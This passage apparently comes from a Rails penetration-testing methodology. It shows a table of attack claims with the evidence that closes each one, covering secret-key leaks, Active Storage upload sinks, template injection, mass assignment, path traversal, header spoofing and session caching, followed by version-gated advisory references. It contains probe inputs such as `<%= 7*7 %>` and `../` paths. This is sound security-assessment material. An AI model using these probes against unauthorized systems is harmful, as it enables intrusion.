| A leaked `secret_key_base`/`master.key` is reachable | file-read, repo, and loot paths all fail to surface it (Phases 2, 5) |
| An upload reaches a file-read or code-execution sink | analyzers are patched (≥8.1.4.1/8.0.5.2) or disabled, and no user input becomes a blob key (Phase 5b) |
| User input survives into a template render | `<%= 7*7 %>` never reflects `49` on any sink (Phase 4) |
| An unpermitted attribute can be mass-assigned | no `permit!`/`each_key` return-value sink, and privileged columns do not change under a crafted param (Phase 6) |
| A crafted `Accept`/filename reads an arbitrary file | `render file:` is format-pinned and download params reject `../` and absolute paths (Phase 5) |
| Client-supplied headers decide identity or limits | a forged `Forwarded`/`X-Forwarded-*` does not move the IP bucket, and the stack is Rack-2 or ≥8.1.4.1 (Phase 9) |
| A shared cache stores a session cookie | no proxy-blob response ships `Set-Cookie` with a cacheable header (Phase 9) |

The claim you can rarely close from outside: whether a sibling service (gitweb) or a stale-pinned container exposes source/credentials you never found. Name it as a residual on the customer's deployment, not a property you proved absent.

## References

Primary sources consulted and verified for this methodology (version gates, mechanisms, and fix versions):

- Rails release (2026-03-23), 7.2.3.1 / 8.0.4.1 / 8.1.2.1 — https://rubyonrails.org/2026/3/23/Rails-Versions-7-2-3-1-8-0-4-1-and-8-1-2-1-have-been-released
- Rails release (2026-11-04), 8.0.5.2 / 8.1.4.1 — https://rubyonrails.org/2026/11/4/Rails-8.0.5.2-and-8.1.4.1-have-been-released
- GHSA-f3w6-w445-fwh9, Active Storage ImageMagick-coder file write/read (CVE-2026-122006) — https://github.com/advisories/GHSA-f3w6-w445-fwh9
- GHSA-v924-7rp8-4mxh, Active Storage extension-selected decoder RCE (CVE-2026-126186) — https://github.com/advisories/GHSA-v924-7rp8-4mxh
- GHSA-wm3x-v3qw-4jh3, Strong Parameters `each_key` bypass (CVE-2026-126081) — https://github.com/advisories/GHSA-wm3x-v3qw-4jh3
- GHSA-9xrj-h377-fr87, Active Storage DiskService path traversal (CVE-2026-33195) — https://github.com/advisories/GHSA-9xrj-h377-fr87
- GHSA-2gff-2mmg-m73p, `RemoteIp` `Forwarded`-header spoofing (CVE-2026-126083) — https://github.com/advisories/GHSA-2gff-2mmg-m73p
- GHSA-x6mj-8jx9-qhqv, session leak via Active Storage proxy + shared cache (CVE-2026-126077) — https://github.com/advisories/GHSA-x6mj-8jx9-qhqv
- GHSA-pgm4-439c-5jp6, Action Pack debug-exceptions XSS (CVE-2026-33167) — https://github.com/advisories/GHSA-pgm4-439c-5jp6
- GHSA-mxw3-3hh2-x2mh, `Rack::Directory` traversal (CVE-2026-22860) — https://github.com/advisories/GHSA-mxw3-3hh2-x2mh
- RubySec advisory, CVE-2026-22860 — https://rubysec.com/advisories/CVE-2026-22860/
- Rack CHANGELOG (3.2.5 security fixes) — https://github.com/rack/rack/blob/main/CHANGELOG.md
- GHSA-2p68-f74v-9wc6, ActiveSupport cache-store deserialization (CVE-2020-8165) — https://github.com/advisories/GHSA-2p68-f74v-9wc6
- NVD, CVE-2019-5418 (ActionView file disclosure) — https://nvd.nist.gov/vuln/detail/CVE-2019-5418
- NVD, CVE-2022-25765 (pdfkit command injection) — https://nvd.nist.gov/vuln/detail/CVE-2022-25765
- NVD, CVE-2025-2304 (Camaleon CMS mass assignment) — https://nvd.nist.gov/vuln/detail/CVE-2025-2304
